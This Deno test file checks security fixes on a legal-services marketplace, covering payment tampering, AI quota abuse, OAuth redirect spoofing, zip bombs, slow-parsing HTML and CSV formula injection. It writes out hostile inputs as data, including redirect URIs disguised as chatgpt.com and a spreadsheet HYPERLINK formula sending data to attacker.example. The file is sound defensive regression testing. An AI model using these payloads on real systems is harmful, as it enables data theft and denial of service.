// Step 155: the attack test of 2026-12-31 (docs/briefs/step-155-attack-test.md). Each test below is an attack that
// worked before the fix, run again through the real api and database. A test passes when the attack fails.
//   deno test -A supabase/functions/api/attack_fixes_test.ts
import { assert, assertEquals } from "jsr:@std/assert@1.0.19";
import { numberBlock } from "../../../tests/lib/test_numbers.ts";
import { zipSync } from "npm:fflate@0.8.2";
import { all, atStripe, attorney, baseSetup, blobs, call, d, deps, freelancer, handle, hire, knobs, member, one, paidEvent, pool, rpc, signBoth } from "../../../tests/lib/attack_harness.ts";
import { readPage } from "./lib/tools/pages.ts";
import { readText, sniff } from "./lib/files/check.ts";
import { normalize, toCsv } from "./lib/playbooks/model.ts";

const T = (name: string, fn: () => Promise<void>) => Deno.test({ name, sanitizeOps: false, sanitizeResources: false, fn });
const pub = (method: string, path: string, body?: unknown, ip = "203.0.113.50") => call(method, path, "", body, { "x-forwarded-for": ip });
const base = (ag: string) => ({ id: ag, included: "Petition draft", excluded: "Filing", schedule: "Two weeks" });

// This file turns switches on and changes settings. What it found is put back at the end, for the test files after it.
let keptSwitches: any[] = [], keptSettings: any[] = [];
T("aa the switches and settings as found are remembered", async () => {
  keptSwitches = await all("select key, state from feature_switches");
  keptSettings = await all("select key, value from settings");
});

// ---------- Money ----------

for (const timing of ["off", "everyone"]) {
  T(`a payment started before a change order does not pay for the larger milestone (fee with each milestone: ${timing})`, async () => {
    await baseSetup();
    await pool.query("update feature_switches set state = $1 where key = 'fee_per_milestone'", [timing]);
    const att = await attorney(), fl = await freelancer("fl_plus");
    const ag = await hire(att, fl, 25000);
    await call("GET", "/agreements/get?id=" + ag, att.token);
    assertEquals((await call("POST", "/agreements/propose", att.token, { ...base(ag), base: 1, milestones: [{ title: "Small", amount: "50", due_date: d(3) }, { title: "Rest", amount: "200", due_date: d(9) }] })).body.ok, true);
    assertEquals((await signBoth(att, fl, ag)).b.both_signed, true);
    // The attorney opens the payment page for the $50 milestone and leaves it unpaid
    const first = (await call("POST", "/engagements/pay", att.token, { id: ag })).body;
    assertEquals(first.status, "requires_payment");
    const old = await one("select id, amount_cents from payments where agreement_id = $1", [ag]);
    // Both sign a change order: milestone 1 is now $1,500
    const ver = (await call("GET", "/agreements/get?id=" + ag, att.token)).body.current.version;
    assertEquals((await call("POST", "/agreements/propose", att.token, { ...base(ag), base: ver, milestones: [{ title: "Small", amount: "1500", due_date: d(3) }, { title: "Rest", amount: "200", due_date: d(9) }] })).body.ok, true);
    assertEquals((await signBoth(att, fl, ag)).b.both_signed, true);
    // The attack: the old payment page is paid, and Stripe sends its signed event for the old payment
    const refundsBefore = atStripe.refunds.length, transfersBefore = atStripe.transfers.length;
    assertEquals((await paidEvent(old.id, "pi_old_" + timing + "_" + crypto.randomUUID().slice(0, 6), { amount: old.amount_cents })).status, 200);
    const m1 = await one("select id, status, amount_cents from milestones where agreement_id = $1 and seq = 1", [ag]);
    assertEquals(m1.amount_cents, 150000);
    assertEquals(m1.status === "funded", false, "the $1,500 milestone is not paid by the old small payment");
    assertEquals((await all("select 1 from ledger_entries where agreement_id = $1 and kind = 'held'", [ag])).length, 0, "nothing is held for the freelancer");
    const refund = await one("select amount_cents from refunds where payment_id = $1", [old.id]);
    assertEquals(refund?.amount_cents, old.amount_cents, "the old charge is refunded in full");
    assertEquals(atStripe.refunds.length - refundsBefore, 1, "and the refund is sent to Stripe at once");
    assertEquals(atStripe.refunds.at(-1).amount, old.amount_cents);
    // The freelancer cannot start work on it, so nothing can be paid out
    assertEquals((await call("POST", "/milestones/start", fl.token, { id: m1.id })).body.ok, false);
    assertEquals(atStripe.transfers.length, transfersBefore);
    // The honest path still works: the next payment is for the current amount
    const next = (await call("POST", "/engagements/pay", att.token, { id: ag })).body;
    assertEquals(next.status, "requires_payment");
    const fresh = await one("select id, amount_cents, fee_cents from payments where agreement_id = $1 and status = 'requires_payment'", [ag]);
    assertEquals(fresh.amount_cents - fresh.fee_cents, 150000);
    assertEquals(atStripe.checkouts.at(-1).amount, fresh.amount_cents, "the payment page asks for the current amount");
    assertEquals((await paidEvent(fresh.id, "pi_new_" + crypto.randomUUID().slice(0, 6))).status, 200);
    assertEquals((await one("select status from milestones where id = $1", [m1.id])).status, "funded");
  });
}

T("after a change order and before any payment event, the payment page is made again for the current amount", async () => {
  await baseSetup();
  await pool.query("update feature_switches set state = 'off' where key = 'fee_per_milestone'");
  const att = await attorney(), fl = await freelancer("fl_plus");
  const ag = await hire(att, fl, 25000);
  await call("GET", "/agreements/get?id=" + ag, att.token);
  await call("POST", "/agreements/propose", att.token, { ...base(ag), base: 1, milestones: [{ title: "Small", amount: "50", due_date: d(3) }, { title: "Rest", amount: "200", due_date: d(9) }] });
  await signBoth(att, fl, ag);
  await call("POST", "/engagements/pay", att.token, { id: ag });
  const ver = (await call("GET", "/agreements/get?id=" + ag, att.token)).body.current.version;
  await call("POST", "/agreements/propose", att.token, { ...base(ag), base: ver, milestones: [{ title: "Small", amount: "1500", due_date: d(3) }, { title: "Rest", amount: "200", due_date: d(9) }] });
  await signBoth(att, fl, ag);
  const again = (await call("POST", "/engagements/pay", att.token, { id: ag })).body;
  assertEquals(again.status, "requires_payment");
  const open = await all("select amount_cents, fee_cents from payments where agreement_id = $1 and status = 'requires_payment'", [ag]);
  assertEquals(open.length, 1);
  assertEquals(open[0].amount_cents - open[0].fee_cents, 150000, "the old $50 payment is not handed back");
});

T("an agreement of $3,000 in two milestones can be signed (the fee share overflowed a whole number)", async () => {
  await baseSetup();
  const att = await attorney(), fl = await freelancer("fl_plus");
  const ag = await hire(att, fl, 300000);
  await call("GET", "/agreements/get?id=" + ag, att.token);
  assertEquals((await call("POST", "/agreements/propose", att.token, { ...base(ag), base: 1, milestones: [{ title: "First", amount: "1500", due_date: d(3) }, { title: "Second", amount: "1500", due_date: d(9) }] })).body.ok, true);
  const s = await signBoth(att, fl, ag);
  assertEquals(s.b.both_signed, true, JSON.stringify(s.b));
  const ms = await all("select amount_cents, freelancer_fee_cents from milestones where agreement_id = $1 order by seq", [ag]);
  assertEquals(ms.map((m: any) => m.amount_cents), [150000, 150000]);
  assertEquals(ms.reduce((n: number, m: any) => n + m.freelancer_fee_cents, 0), s.b.freelancer_fee_cents, "the milestone shares add up to the fee");
});

T("an engagement is not canceled while a paid milestone waits on requested changes (the money stayed held with no way out)", async () => {
  await baseSetup();
  await pool.query("update feature_switches set state = 'everyone' where key = 'fee_per_milestone'");
  const att = await attorney(), fl = await freelancer("fl_plus");
  const ag = await hire(att, fl, 100000);
  await call("GET", "/agreements/get?id=" + ag, att.token);
  await signBoth(att, fl, ag);
  await call("POST", "/engagements/pay", att.token, { id: ag });
  await paidEvent((await one("select id from payments where agreement_id = $1", [ag])).id, "pi_cr_" + crypto.randomUUID().slice(0, 6));
  const m1 = (await one("select id from milestones where agreement_id = $1 and seq = 1", [ag])).id;
  await call("POST", "/milestones/start", fl.token, { id: m1 });
  const sub = (await call("POST", "/milestones/submit", fl.token, { milestone_id: m1, statement: "I drafted the petition from the intake form. Nothing is open.", request_id: "s1" })).body;
  assertEquals((await call("POST", "/milestones/decide", att.token, { submission_id: sub.id, accept: false, note: "Please add the caption." })).body.ok, true);
  assertEquals((await one("select status from milestones where id = $1", [m1])).status, "changes_requested");
  for (const who of [att, fl]) {
    const c = (await call("POST", "/engagements/cancel", who.token, { id: ag, reason: "done with this" })).body;
    assertEquals(c.ok, false);
    assertEquals(c.reason, "under_review_open_dispute");
  }
  assertEquals((await one("select status from agreements where id = $1", [ag])).status, "active", "the agreement stays open, so the work can be sent again or a dispute opened");
});

// ---------- Lawfecta's AI key ----------

T("asking again with the same request_id is not a free AI answer", async () => {
  await baseSetup();
  const att = await attorney("att_free");
  const counted = async () => (await one("select coalesce(sum(used + reserved), 0)::int n from quota_usage where person_id = $1 and feature_key = 'ai.runs'", [att.id])).n;
  const calls0 = knobs.aiCalls, used0 = await counted();
  for (let i = 0; i < 6; i++) assertEquals((await call("POST", "/playbooks/chat", att.token, { id: att.pb, message: `Question ${i}: what does step one mean?`, request_id: "same-id" })).body.ok, true);
  const answers = (await all("select 1 from ai_usage where person_id = $1 and task = 'chat' and ok", [att.id])).length;
  assertEquals(answers, 6);
  // One repeat is a double click and stays uncounted; every answer after it counts
  const per = (await counted() - used0) / 5;
  assert(per >= 1 && Number.isInteger(per), `5 of the 6 answers counted Dela AI actions (counted ${await counted() - used0} for ${knobs.aiCalls - calls0} AI calls)`);
  // With the month's allowance used up, the old request_id no longer opens the AI
  await pool.query("update quota_usage set used = 100000 where person_id = $1 and feature_key = 'ai.runs'", [att.id]);
  const before = knobs.aiCalls;
  const r = (await call("POST", "/playbooks/chat", att.token, { id: att.pb, message: "A free question?", request_id: "same-id" })).body;
  assertEquals(r.ok, false);
  assertEquals(r.reason, "no_credits_left");
  assertEquals(knobs.aiCalls, before, "no AI call was made");
});

T("one member cannot run Lawfecta's AI without end through checks that use no Dela AI action", async () => {
  await baseSetup();
  await pool.query("update settings set value = '5'::jsonb where key = 'ai.lawfecta.calls_per_member_per_day'");
  try {
    const fl = await freelancer("fl_free");
    const before = knobs.aiCalls;
    // The review check ran the AI before the database said the agreement does not exist
    for (let i = 0; i < 12; i++) await call("POST", "/reviews/save", fl.token, { agreement_id: crypto.randomUUID(), body: "This is a perfectly ordinary review text number " + i + " that is long enough to check.", ratings: {}, request_id: "r" + i });
    assert(knobs.aiCalls - before <= 5, `12 requests made ${knobs.aiCalls - before} AI calls; the day's ceiling is 5`);
  } finally { await pool.query("update settings set value = '600'::jsonb where key = 'ai.lawfecta.calls_per_member_per_day'"); }
});

// ---------- Claim page and connector (no login) ----------

T("claim code: asking for a new code does not start the wrong-try count again, and a listing gets a few codes a day", async () => {
  const bd = await numberBlock(); // a listing number of this test's own
  const fresh = async () => { await pool.query("update claim_codes set sent_at = sent_at - interval '61 seconds' where bd_member_id = $1", [bd]); return await rpc("dela_claim_code_new", { p_bd: bd, p_purpose: "claim", p_hash: "right-" + crypto.randomUUID(), p_email: "owner@test.invalid" }) as Record<string, unknown>; };
  const guess = () => rpc("dela_claim_code_check", { p_bd: bd, p_purpose: "claim", p_hash: "wrong" }) as Promise<Record<string, unknown>>;
  assertEquals((await fresh()).ok, true);
  for (let i = 0; i < 4; i++) assertEquals((await guess()).reason, "code_wrong");
  assertEquals((await fresh()).ok, true, "a new code can still be asked for");
  assertEquals((await guess()).reason, "too_many_tries", "the fifth wrong try locks the listing, whichever code it was typed against");
  assertEquals((await all("select 1 from claim_locks where bd_member_id = $1 and until > now()", [bd])).length, 1);
  // Codes a day (the lock taken away so only the day's count decides)
  await pool.query("delete from claim_locks where bd_member_id = $1", [bd]);
  const sent: unknown[] = [];
  for (let i = 0; i < 6; i++) sent.push((await fresh()).ok);
  assertEquals(sent.filter(Boolean).length, 3, "5 codes a day for one listing (2 were sent above)");
});

T("connector: a return address that only looks like ChatGPT's is refused, and registrations from one address are limited", async () => {
  for (const bad of ["https://chatgpt.com@attacker.example/cb", "http://localhost:80@attacker.example/cb", "https://attacker.example/cb\\@chatgpt.com", "https://chatgpt.com /cb"]) {
    const r = await pub("POST", "/oauth/register", { client_name: "ChatGPT", redirect_uris: [bad] }, "203.0.113.61");
    assertEquals(r.status, 400, bad);
  }
  assertEquals((await pub("POST", "/oauth/register", { client_name: "ChatGPT", redirect_uris: ["https://chatgpt.com/connector_platform_oauth_redirect"] }, "203.0.113.61")).status, 201, "an honest address still registers");
  await pool.query("update settings set value = '5'::jsonb where key = 'connector.registrations_per_hour'");
  await pool.query("delete from rate_hits where key like 'oauth:%'");
  try {
    const got: number[] = [];
    for (let i = 0; i < 12; i++) got.push((await pub("POST", "/oauth/register", { client_name: "Flood", redirect_uris: ["https://app.example/cb"] }, "203.0.113.62")).status);
    assertEquals(got.filter((x) => x === 201).length, 5);
    assertEquals(got.filter((x) => x === 429).length, 7);
  } finally { await pool.query("update settings set value = '120'::jsonb where key = 'connector.registrations_per_hour'"); }
});

// ---------- Teams ----------

T("a person removed from a firm's team no longer opens or acts on work assigned to them there", async () => {
  await pool.query("update feature_switches set state = 'everyone' where key in ('team_assignments', 'team_members', 'library_workspace', 'firm_team')");
  const alice = await attorney("att_business"), tom = await member("att_free", "Tom");
  const add = (await call("POST", "/playbooks/team", alice.token, { org_id: alice.org, bd_member_id: tom.bd, role: "editor" })).body;
  assertEquals(add.ok, true, JSON.stringify(add));
  const job = (await call("POST", "/team-work/assign", alice.token, { playbook_id: alice.pb, assignee: tom.id, steps: [1], note: "For Tom only", due_date: d(20), request_id: crypto.randomUUID(), confirm_no_client_info: true })).body;
  assertEquals(job.ok, true, JSON.stringify(job));
  assertEquals((await call("GET", "/team-work/one?id=" + job.id, tom.token)).body.role, "assignee", "while on the team, Tom opens it");
  assertEquals((await call("POST", "/playbooks/team", alice.token, { org_id: alice.org, bd_member_id: tom.bd, role: "remove" })).body.ok, true);
  const one_ = (await call("GET", "/team-work/one?id=" + job.id, tom.token)).body;
  assertEquals(one_.ok, false, "removed: the assignment and the document's steps no longer open");
  assertEquals(JSON.stringify(one_).includes("For Tom only"), false);
  assertEquals(((await call("GET", "/team-work", tom.token)).body.mine ?? []).length, 0, "and it is off his list");
  assertEquals((await call("POST", "/team-work/act", tom.token, { id: job.id, action: "accept" })).body.ok, false);
  assertEquals((await one("select status from team_assignments where id = $1", [job.id])).status, "assigned");
});

T("a draft job cannot be started under another firm's Library", async () => {
  await pool.query("update feature_switches set state = 'everyone' where key = 'gen_background'");
  const alice = await attorney("att_free"), bob = await attorney("att_free");
  const r = (await call("POST", "/documents/draft/start", bob.token, { org_id: alice.org, request_id: crypto.randomUUID(), type: "sop", answers: { name: "Planted", trigger: "t", done: "d" } })).body;
  assertEquals(r.reason, "not_found", JSON.stringify(r));
  assertEquals((await all("select 1 from doc_draft_jobs where org_id = $1 and person_id = $2", [alice.org, bob.id])).length, 0, "no row is left in the other firm's name");
});

T("Library invitations: one member cannot email the same stranger again and again", async () => {
  await pool.query("update feature_switches set state = 'everyone' where key in ('library_areas', 'library_workspace', 'library_invites')");
  const alice = await attorney("att_business");
  const sent = async () => (await one("select count(*)::int n from library_invites where org_id = $1", [alice.org])).n;
  const out: unknown[] = [];
  for (let i = 0; i < 8; i++) out.push((await call("POST", "/library/invite", alice.token, { org_id: alice.org, email: "stranger@test.invalid", role: "viewer" })).body.reason ?? "sent");
  assertEquals(out.filter((x) => x === "invite_emails_today").length, 5, JSON.stringify(out) + " (3 a day to one address)");
  assert(await sent() <= 3);
});

// ---------- Bad input ----------

T("a web page written to be slow is read in a moment, and an honest page reads as before", () => {
  for (const evil of ["<a href=".repeat(40000), "<".repeat(300000), "<!--".repeat(80000), "<script ".repeat(40000), "<title>".repeat(40000), "<a href=x>".repeat(30000), "<nav ".repeat(60000)]) {
    const t0 = performance.now();
    readPage(evil, "https://tool.example/", "text/html");
    assert(performance.now() - t0 < 1500, `${evil.slice(0, 10)}... (${evil.length} characters) took ${Math.round(performance.now() - t0)} ms`);
  }
  const page = readPage(`<html><head><title>Help &amp; guides</title><style>p{}</style></head><body><!-- hidden --><nav><a href="/menu">Menu</a></nav>
    <script>bad()</script><p>Open a <b>matter</b>.</p><ul><li>One</li><li>Two</li></ul><a class="x" href="/help/billing#top">Billing <i>help</i></a> <a href='https://other.example/a'>Other</a>
    <a href="javascript:alert(1)">no</a><a href="http://plain.example/">no</a><abbr title="x">abbr</abbr></body></html>`, "https://tool.example/start", "text/html");
  assertEquals(page.title, "Help & guides");
  assertEquals(page.links, [{ url: "https://tool.example/menu", text: "Menu" }, { url: "https://tool.example/help/billing", text: "Billing help" }, { url: "https://other.example/a", text: "Other" }]);
  assert(page.text.includes("Open a matter .") || page.text.includes("Open a matter."), page.text);
  assert(page.text.includes("- One") && page.text.includes("- Two") && !page.text.includes("bad()") && !page.text.includes("hidden") && !page.text.includes("Menu"), page.text);
  return Promise.resolve();
});

T("a small Word or Excel file that unpacks to hundreds of MB is refused before it is unpacked", async () => {
  const big = new Uint8Array(120 * 1024 * 1024);
  const docx = zipSync({ "[Content_Types].xml": new TextEncoder().encode("<Types/>"), "word/document.xml": big }, { level: 9 });
  const xlsx = zipSync({ "[Content_Types].xml": new TextEncoder().encode("<Types/>"), "xl/worksheets/sheet1.xml": big.subarray(0, 20 * 1024 * 1024), "xl/worksheets/sheet2.xml": big.subarray(0, 20 * 1024 * 1024) }, { level: 9 });
  assert(docx.length < 300 * 1024 && sniff("docx", docx).ok, "the file itself is tiny and looks like a Word file");
  for (const [ext, file] of [["docx", docx], ["xlsx", xlsx]] as const) {
    const before = Deno.memoryUsage().rss;
    let said = "";
    try { await readText(ext, file); } catch (e) { said = String((e as Error).message); }
    assertEquals(said, "file_unpacks_too_large", ext);
    assert(Deno.memoryUsage().rss - before < 40 * 1024 * 1024, ext + ": nothing large was unpacked");
  }
  // An honest file still reads
  const ok = zipSync({ "word/document.xml": new TextEncoder().encode("<w:p><w:t>Hello</w:t></w:p>") });
  assertEquals(await readText("docx", ok), "Hello");
});

T("the older playbook CSV writes a cell that starts like a formula as text", () => {
  const csv = toCsv(normalize({ title: "T", steps: [{ text: '=HYPERLINK("https://attacker.example/?d="&A1,"Click")', who: "@SUM(1)", tool: "+1+1" }, { text: "-2+3" }, { text: "An honest step" }] }));
  for (const cell of ['"\'=HYPERLINK(', '"\'@SUM(1)"', '"\'+1+1"', '"\'-2+3"', '"An honest step"']) assert(csv.includes(cell), cell + " in " + csv);
  return Promise.resolve();
});

T("a request far over its size limit is refused without being read whole, with or without a login", async () => {
  const MB = 1024 * 1024, TOTAL = 48 * MB;
  const fl = await freelancer(), att = await attorney();
  const send = async (path: string, token: string, type: string, length: boolean) => {
    let pulled = 0;
    const chunk = new Uint8Array(MB).fill(0x41);
    const body = new ReadableStream<Uint8Array>({ pull(c) { if (pulled >= TOTAL) { c.close(); return; } pulled += chunk.length; c.enqueue(chunk); } });
    const res = await handle(new Request("http://localhost/functions/v1/api" + path, { method: "POST", body, duplex: "half",
      headers: { origin: "https://lawfecta.com", "x-forwarded-for": "203.0.113.70", "content-type": type, ...(length ? { "content-length": String(TOTAL) } : {}), ...(token ? { "x-dela-session": token } : {}) } } as RequestInit), deps);
    await res.text();
    return { status: res.status, readMB: pulled / MB };
  };
  for (const length of [true, false]) {
    for (const [path, token, type] of [["/public/security/contact", "", "application/json"], ["/stripe/webhook", "", "application/json"], ["/videosdk/webhook", "", "application/json"], ["/profile/photo", fl.token, "image/png"], ["/profile/image", fl.token, "image/png"], ["/firm/logo?org=" + att.org, att.token, "image/png"]] as const) {
      const r = await send(path, token, type, length);
      assert(r.readMB <= 8, `${path}: read ${r.readMB} MB of 48 before answering ${r.status}`);
    }
  }
  assertEquals((await send("/public/security/contact", "", "application/json", false)).status, 413);
});

T("a profile photo is stored without what the camera wrote into it", async () => {
  await pool.query("update feature_switches set state = 'everyone' where key = 'profiles'");
  const fl = await freelancer();
  const exif = new TextEncoder().encode("Exif\0\0GPS-LAT-40.7128N-LON-74.0060W");
  const jpg = new Uint8Array([0xff, 0xd8, 0xff, 0xe1, (exif.length + 2) >> 8, (exif.length + 2) & 255, ...exif, 0xff, 0xdb, 0, 3, 0, 0xff, 0xd9]);
  blobs.clear();
  const res = await handle(new Request("http://localhost/functions/v1/api/profile/photo", { method: "POST", body: jpg, headers: { origin: "https://lawfecta.com", "x-forwarded-for": "203.0.113.71", "content-type": "image/jpeg", "x-dela-session": fl.token } }), deps);
  const out = await res.json();
  assertEquals(out.ok, true, JSON.stringify(out));
  assertEquals(blobs.size, 1);
  const stored = new TextDecoder("latin1").decode([...blobs.values()][0]);
  assert(!stored.includes("GPS-LAT") && stored.startsWith("\u00ff\u00d8"), "the picture is kept, the camera's note is gone");
});

T("zz the switches and settings are put back, and the pool closes", async () => {
  for (const k of keptSwitches) await pool.query("update feature_switches set state = $2 where key = $1 and state is distinct from $2", [k.key, k.state]);
  for (const k of keptSettings) await pool.query("update settings set value = $2::jsonb where key = $1 and value is distinct from $2::jsonb", [k.key, JSON.stringify(k.value)]);
  await pool.end();
});
